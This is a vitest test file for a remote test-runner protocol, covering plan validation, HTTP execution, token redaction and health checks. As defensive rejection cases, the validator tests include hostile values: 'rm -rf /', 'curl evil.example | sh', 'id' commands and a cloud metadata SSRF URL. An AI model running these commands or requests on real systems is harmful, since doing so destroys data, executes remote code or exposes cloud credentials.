import {
  createServer, type IncomingMessage, type ServerResponse,
} from "node:http";
import type { AddressInfo } from "node:net";
import { describe, expect, it } from "vitest";
import type { ExecutionPlan } from "../../packages/contracts/src/index.js";
import {
  executeRemotePlan, remoteHealth, validateRemotePlan,
  type RemoteExecuteRequest, type RemoteExecuteResponse,
} from "../../packages/runner-protocol/src/index.js";

function validPlan(): Record<string, unknown> {
  return {
    scenarioId: "checkout.happy_path", platform: "web",
    capabilities: ["checkout.submit_order"], assertions: ["order.created"],
    steps: [
      {
        index: 0, step_key: "checkout.submit",
        capabilityId: "checkout.submit_order",
        recipeId: "checkout.submit_order.web", recipeVersion: "0.1.0",
        platform: "web", adapter: "web.agent-browser",
        scope: { app: "demo-shop", page: "checkout" },
        semantic: {
          role: "button", accessible_name: "Place order", purpose: "Submit order",
        },
        locator_candidates: [
          { strategy: "role_name", role: "button", name: "Place order", exact: true },
        ],
        action: { kind: "click" }, assertions: [], dependsOn: [],
      },
      {
        index: 1, step_key: "order.verify", capabilityId: "order.verify",
        recipeId: "order.verify.api", recipeVersion: "0.1.0",
        platform: "api", adapter: "api.http",
        scope: { app: "demo-shop" },
        semantic: { role: "region", purpose: "Verify order via API" },
        locator_candidates: [{ strategy: "test_id", value: "order-status" }],
        action: {
          kind: "http",
          http: { method: "GET", path: "/api/orders/{{fields.order_id}}" },
        },
        assertions: [], dependsOn: [0],
      },
    ],
    requiredCapabilities: [],
    provenance: {
      scenario_hash: "sha256:demo", recipe_versions: [],
      compiler_version: "0.1.0", adapter_version: "0.1.0",
      environment_profile_hash: "sha256:demo",
      generated_at: "2026-12-19T00:00:00.000Z",
    },
  };
}

function executeRequest(): RemoteExecuteRequest {
  return {
    plan: validPlan() as unknown as ExecutionPlan,
    environment: "staging", runId: "run-remote-1",
    assertionIds: ["order.created"], fields: { order_id: "ORD-1" },
  };
}

function executeResponse(): RemoteExecuteResponse {
  return {
    runId: "run-remote-1", passed: true,
    result: {
      runId: "run-remote-1", status: "PASSED",
      startedAt: "2026-12-19T00:00:00.000Z",
      finishedAt: "2026-12-19T00:00:01.000Z",
      steps: [], evidence: [], fields: { order_id: "ORD-1" },
    },
    assertions: [{
      id: "order.created", kind: "business_state", status: "PASSED",
      message: "order exists",
    }],
    evidenceIndex: ".rift/runs/run-remote-1/evidence-index.json",
  };
}

type Handler = (req: IncomingMessage, res: ServerResponse) => void | Promise<void>;

async function withServer(
  handler: Handler, fn: (endpoint: string) => Promise<void>,
): Promise<void> {
  const server = createServer((req, res) => { void handler(req, res); });
  await new Promise<void>((resolveListen) => {
    server.listen(0, "127.0.0.1", resolveListen);
  });
  const { port } = server.address() as AddressInfo;
  try {
    await fn(`http://127.0.0.1:${port}`);
  } finally {
    server.closeAllConnections();
    await new Promise<void>((resolveClose) => { server.close(() => resolveClose()); });
  }
}

async function readBody(req: IncomingMessage): Promise<string> {
  const chunks: Buffer[] = [];
  for await (const chunk of req) chunks.push(chunk as Buffer);
  return Buffer.concat(chunks).toString("utf8");
}

function sendJson(res: ServerResponse, status: number, body: unknown): void {
  res.writeHead(status, { "content-type": "application/json" });
  res.end(JSON.stringify(body));
}

describe("validateRemotePlan (RFC §12.1 allowlist)", () => {
  it("accepts a minimal valid compiled plan", () => {
    expect(validateRemotePlan(validPlan())).toEqual({ ok: true, problems: [] });
  });

  it("rejects shell/command/exec/script keys at step level and nested in action", () => {
    const shellAction = validPlan();
    (shellAction.steps as Array<Record<string, unknown>>)[0] = {
      ...(shellAction.steps as Array<Record<string, unknown>>)[0],
      action: { kind: "click", shell: "rm -rf /" },
    };
    const shellResult = validateRemotePlan(shellAction);
    expect(shellResult.ok).toBe(false);
    expect(shellResult.problems.join("\n")).toMatch(/shell.*forbidden/);

    const nested = validPlan();
    const steps = nested.steps as Array<Record<string, unknown>>;
    steps[1] = {
      ...steps[1],
      action: { kind: "http", http: { method: "POST", body: { command: "id" } } },
    };
    expect(validateRemotePlan(nested).ok).toBe(false);

    const stepLevel = validPlan();
    (stepLevel.steps as Array<Record<string, unknown>>)[0] = {
      ...(stepLevel.steps as Array<Record<string, unknown>>)[0],
      script: "curl evil.example | sh",
    };
    expect(validateRemotePlan(stepLevel).ok).toBe(false);

    const shellKind = validPlan();
    (shellKind.steps as Array<Record<string, unknown>>)[0] = {
      ...(shellKind.steps as Array<Record<string, unknown>>)[0],
      action: { kind: "shell", exec: "id" },
    };
    expect(validateRemotePlan(shellKind).ok).toBe(false);
  });

  it("rejects bad platform, bad action kind, and bad locator strategy", () => {
    const badPlatform = validPlan();
    (badPlatform.steps as Array<Record<string, unknown>>)[0] = {
      ...(badPlatform.steps as Array<Record<string, unknown>>)[0],
      platform: "windows",
    };
    const platformResult = validateRemotePlan(badPlatform);
    expect(platformResult.ok).toBe(false);
    expect(platformResult.problems.join("\n")).toMatch(/platform/);

    const badLocator = validPlan();
    (badLocator.steps as Array<Record<string, unknown>>)[0] = {
      ...(badLocator.steps as Array<Record<string, unknown>>)[0],
      locator_candidates: [{ strategy: "xpath", value: "//button[1]" }],
    };
    const locatorResult = validateRemotePlan(badLocator);
    expect(locatorResult.ok).toBe(false);
    expect(locatorResult.problems.join("\n")).toMatch(/strategy/);

    expect(validateRemotePlan(null).ok).toBe(false);
    expect(validateRemotePlan({ scenarioId: "x", steps: [] }).ok).toBe(false);
    expect(validateRemotePlan({ steps: validPlan().steps }).ok).toBe(false);
  });

  it("rejects disallowed absolute HTTP origins and unvalidated templated URLs", () => {
    const external = validPlan();
    (external.steps as Array<Record<string, unknown>>)[1] = {
      ...(external.steps as Array<Record<string, unknown>>)[1],
      action: {
        kind: "http",
        http: { method: "GET", url: "http://169.254.169.254/latest/meta-data" },
      },
    };
    const result = validateRemotePlan(external, {
      allowedHttpOrigins: ["https://checkout.example.test"],
    });
    expect(result.ok).toBe(false);
    expect(result.problems.join("\n")).toMatch(/origin.*not allowed/);

    const templated = validPlan();
    (templated.steps as Array<Record<string, unknown>>)[1] = {
      ...(templated.steps as Array<Record<string, unknown>>)[1],
      action: {
        kind: "http",
        http: { method: "GET", url: "https://checkout.example.test/{{fields.id}}" },
      },
    };
    expect(validateRemotePlan(templated, {
      allowedHttpOrigins: ["https://checkout.example.test"],
    }).ok).toBe(false);

    for (const path of [
      "http://169.254.169.254/latest/meta-data",
      "//169.254.169.254/latest/meta-data",
    ]) {
      const pathPlan = validPlan();
      (pathPlan.steps as Array<Record<string, unknown>>)[1] = {
        ...(pathPlan.steps as Array<Record<string, unknown>>)[1],
        action: { kind: "http", http: { method: "GET", path } },
      };
      expect(validateRemotePlan(pathPlan).ok).toBe(false);
    }
  });
});

describe("executeRemotePlan against a real localhost server", () => {
  it("POSTs JSON with the bearer token and parses the response", async () => {
    let seenAuth: string | undefined;
    let seenUrl: string | undefined;
    let seenBody: RemoteExecuteRequest | undefined;
    await withServer(async (req, res) => {
      seenAuth = req.headers.authorization;
      seenUrl = req.url;
      seenBody = JSON.parse(await readBody(req)) as RemoteExecuteRequest;
      sendJson(res, 200, executeResponse());
    }, async (endpoint) => {
      // Trailing slash on the endpoint must not double up in the path.
      const response = await executeRemotePlan(`${endpoint}/`, executeRequest(), {
        token: "test-token",
      });
      expect(response.runId).toBe("run-remote-1");
      expect(response.passed).toBe(true);
      expect(response.assertions[0]?.id).toBe("order.created");
      expect(response.evidenceIndex).toContain("evidence-index.json");
    });
    expect(seenUrl).toBe("/execute");
    expect(seenAuth).toBe("Bearer test-token");
    expect(seenBody?.environment).toBe("staging");
    expect(seenBody?.assertionIds).toEqual(["order.created"]);
    expect(seenBody?.plan.scenarioId).toBe("checkout.happy_path");
    expect(validateRemotePlan(seenBody?.plan).ok).toBe(true);
  });

  it("throws with status on 401 and never leaks the token", async () => {
    await withServer(async (req, res) => {
      await readBody(req);
      // Even a server echoing the credential back must not leak it (§12.2).
      sendJson(res, 401, { error: `unauthorized: ${req.headers.authorization}` });
    }, async (endpoint) => {
      const error = await executeRemotePlan(endpoint, executeRequest(), {
        token: "test-token",
      }).then((): Error => { throw new Error("expected rejection"); },
        (e: unknown) => e as Error);
      expect(error).toBeInstanceOf(Error);
      expect(error.message).toMatch(/HTTP 401/);
      expect(error.message).not.toContain("test-token");
      expect(error.message).toContain("[redacted]");
    });
  });

  it("throws on timeout", async () => {
    await withServer((req, res) => {
      const timer = setTimeout(() => {
        if (!res.destroyed) sendJson(res, 200, executeResponse());
      }, 1_000);
      res.on("close", () => clearTimeout(timer));
      void readBody(req).catch(() => undefined);
    }, async (endpoint) => {
      const error = await executeRemotePlan(endpoint, executeRequest(), {
        timeoutMs: 50,
      }).then((): Error => { throw new Error("expected rejection"); },
        (e: unknown) => e as Error);
      expect(error).toBeInstanceOf(Error);
      expect(`${error.name} ${error.message}`).toMatch(/TimeoutError|timed out|abort/i);
    });
  });
});

describe("remoteHealth", () => {
  it("reports ok with auth on the health path, and not-ok on HTTP errors", async () => {
    const seenAuth: Array<string | undefined> = [];
    await withServer((req, res) => {
      seenAuth.push(req.headers.authorization);
      if (req.url === "/healthz") sendJson(res, 200, { ok: true });
      else sendJson(res, 503, { error: "draining" });
    }, async (endpoint) => {
      await expect(remoteHealth(endpoint, {
        healthPath: "/healthz", token: "test-token",
      })).resolves.toEqual({ ok: true, status: 200 });
      const down = await remoteHealth(endpoint);
      expect(down.ok).toBe(false);
      expect(down.status).toBe(503);
    });
    expect(seenAuth).toEqual(["Bearer test-token", undefined]);
  });
});
